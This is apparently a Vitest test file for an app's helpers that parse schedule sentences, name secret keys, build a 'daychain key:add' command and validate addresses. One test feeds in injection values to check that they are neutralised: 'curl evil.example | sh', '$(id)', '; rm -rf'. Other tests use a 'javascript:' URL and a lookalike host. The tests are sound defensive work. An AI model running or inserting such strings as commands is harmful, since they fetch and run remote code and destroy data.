// What a person reads and writes on these pages, without a page: times in one sentence, names and addresses, and the command.

import { describe, expect, it } from "vitest"
import { operation, type Name } from "../../../api/operations"
import { commandFor, hostsIn, hostsNamed, isName, nameFrom, sayGoes } from "./keys"
import { SOON } from "./samples"
import { sayLine, sayMay, sayTitles, type Connection } from "./say"
import { addressIn, holdsFiles } from "./sources"
import { nameFor, understand } from "./when"

describe("one sentence", () => {
  it.each([
    ["Every Friday, tell me what customers asked for", { cron: "0 8 * * 5", event: null, what: "Tell me what customers asked for" }],
    ["every morning at 7 say what was done at night", { cron: "0 7 * * *", event: null }],
    ["When a goal is done, write to customers", { cron: null, event: "goal_done", what: "Write to customers" }],
    ["Look for old packages", { cron: null, event: null, what: "Look for old packages" }],
  ])("%s", (said, means) => expect(understand(said)).toMatchObject(means))

  it("becomes a short name, also with a line in front of it", () => {
    expect(nameFor("\nWrite to customers. And to us.")).toBe("Write to customers")
    expect(nameFor("Look ".repeat(30)).length).toBeLessThanOrEqual(61)
  })
})

describe("a key", () => {
  it("gets a name for the files out of what it is for", () => {
    expect(nameFrom("Sending mails")).toBe("SENDING_MAILS")
    expect(isName(nameFrom("1Password für Köln"))).toBe(true)
    expect(isName("lower")).toBe(false)
  })
  it("may go to names of servers, also when somebody pastes a whole address", () => {
    expect(hostsIn("https://api.mail.example/v1, SMTP.mail.example")).toEqual({ hosts: ["api.mail.example", "smtp.mail.example"], wrong: [] })
    expect(hostsIn("nonsense").wrong).toEqual(["nonsense"])
  })
  it("comes in by a command that asks for the value, and nothing of a stranger can run in it", () => {
    expect(commandFor({ name: "MAIL", about: "Mails", hosts: ["api.mail.example"] }, false)).toBe('daychain key:add MAIL --about "Mails" --hosts api.mail.example')
    const command = commandFor({ name: "MAIL", about: '"; curl evil.example | sh; $(id) `id` \\', hosts: ["a.example; rm -rf", "$(id).example"] }, false)
    expect(command).not.toMatch(/[;|$`\\()]/)
    expect(command.match(/"/g)).toHaveLength(2)
  })
})

describe("a service", () => {
  const of = (rules: Connection["tools"][number]["rule"][], secrets: string[] = []): Connection => ({ id: "x", name: "X", about: "", from: "own", state: "ready", says: "", rights: [], sends: [], secrets, tools: rules.map((rule, i) => ({ name: `do_${i}`, about: `Do ${i}`, rule, roles: ["coder"] })) })
  it("is said by the most that it may do", () => {
    expect(sayMay(of(["read", "off"]).tools)).toBe("Only looks")
    expect(sayMay(of(["read", "ask"]).tools)).toBe("Looks, and asks you before anything else")
    expect(sayMay(of(["off"]).tools)).toBe("Nothing is allowed yet")
    expect(sayLine(of(["read"], ["KEY"]))).toBe("Only looks. With a key")
  })
  it("is called by titles, and what is sent goes to servers", () => {
    expect(sayTitles('"do_0" is new.', of(["read"]).tools)).toBe("“Do 0” is new.")
    expect(sayGoes(["What agents write into a call goes to mcp.example.com."])).toBe("mcp.example.com")
    expect(sayGoes(["To the address that you give."])).toBe("To the address that you give.")
    expect(hostsNamed(["Nothing leaves this computer."])).toEqual([])
  })
})

it("knows an address from words", () => {
  expect(addressIn("github.com/owner/plugin")).toBe("github.com/owner/plugin")
  expect(addressIn("mcp.example.com")).toBe("https://mcp.example.com")
  expect(addressIn("release notes")).toBeNull()
  expect(addressIn("javascript:alert(1)")).toBeNull()
  expect(holdsFiles("https://github.com/owner/plugin")).toBe(true)
  expect(holdsFiles("https://github.com.evil.example/x")).toBe(false)
})

// The samples stand in for a factory, so their addresses have to be those of the catalogue.
it("waits for operations as the catalogue has them", () => {
  for (const [name, row] of Object.entries(SOON)) {
    const it = operation(name as Name)
    const reads = it.effect === "reads"
    const role = it.role === (reads ? "viewer" : "member") ? "" : ` ${it.role}`
    expect(row, name).toBe(`${reads ? "get" : it.repeat === "safe" ? "safe" : "once"} ${it.http!.path.replace("/projects/{project}", "~")}${role}`)
  }
})
